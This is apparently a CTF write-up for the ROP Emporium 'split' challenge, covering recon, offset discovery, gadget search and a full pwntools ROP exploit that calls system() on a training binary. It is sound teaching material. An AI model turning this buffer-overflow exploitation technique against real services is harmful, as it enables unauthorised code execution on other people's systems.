---
description: Simple ROP
---

# Split

{% embed url="https://ropemporium.com/challenge/split.html" %}

## Recon

First, We check the binary security

<figure><img src="../../../.gitbook/assets/image (4).png" alt=""><figcaption></figcaption></figure>

So, only NX flag that active. Now We will check the gdb.

<figure><img src="../../../.gitbook/assets/image (6).png" alt=""><figcaption></figcaption></figure>

There's only 4 defined functions. `main` function is just a caller for `pwnme` function. `usefulFunction` is a function that call `system()` with `"/bin/ls"` as its args.&#x20;

Also there is one global string named `UsefulString` that contain&#x20;

<figure><img src="../../../.gitbook/assets/image (7).png" alt=""><figcaption></figcaption></figure>

That means we can use this as system() args to open the flag. Using this we can use gadget to fill the argument for `system()` then call the `system@plt`.

## Exploit steps

{% stepper %}
{% step %}
### Find saved RIP offset

Lets use De Brujin pattern&#x20;

<figure><img src="../../../.gitbook/assets/image (8).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (9).png" alt=""><figcaption></figcaption></figure>

We got the offset is 40.
{% endstep %}

{% step %}
### Find the gadget

`usefulString` will used as first argument so we need to fill RDI register with `usefulString`'s address. Now we find the gadget using `ROPgadget` tools.

<figure><img src="../../../.gitbook/assets/image (10).png" alt=""><figcaption></figcaption></figure>
{% endstep %}

{% step %}
### Scripting

We have the offset and the addresses that needed. its time to write the script. For gadget, I will use the `ROP` module from `pwntools` directly. Also, for preventing stack alignment again, I will use `ret` gadget again before return to `system@plt`.

```python
#!/usr/bin/env python3
from pwn import *

exe = context.binary = ELF('split', checksec=False)

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.REMOTE:
        host = args.HOST or 'localhost'
        port = int(args.PORT or 1337)
        return remote(host, port)
    elif args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
b *pwnme+89
continue
'''.format(**locals())

io = start()
rop = ROP(exe)

payload = flat(b"A"*40, rop.find_gadget(['pop rdi', 'ret'])[0], exe.sym['usefulString'], rop.find_gadget(['ret'])[0],exe.plt['system'])
io.sendline(payload)

io.interactive()
```
{% endstep %}
{% endstepper %}

## Flag

<figure><img src="../../../.gitbook/assets/image (11).png" alt=""><figcaption></figcaption></figure>
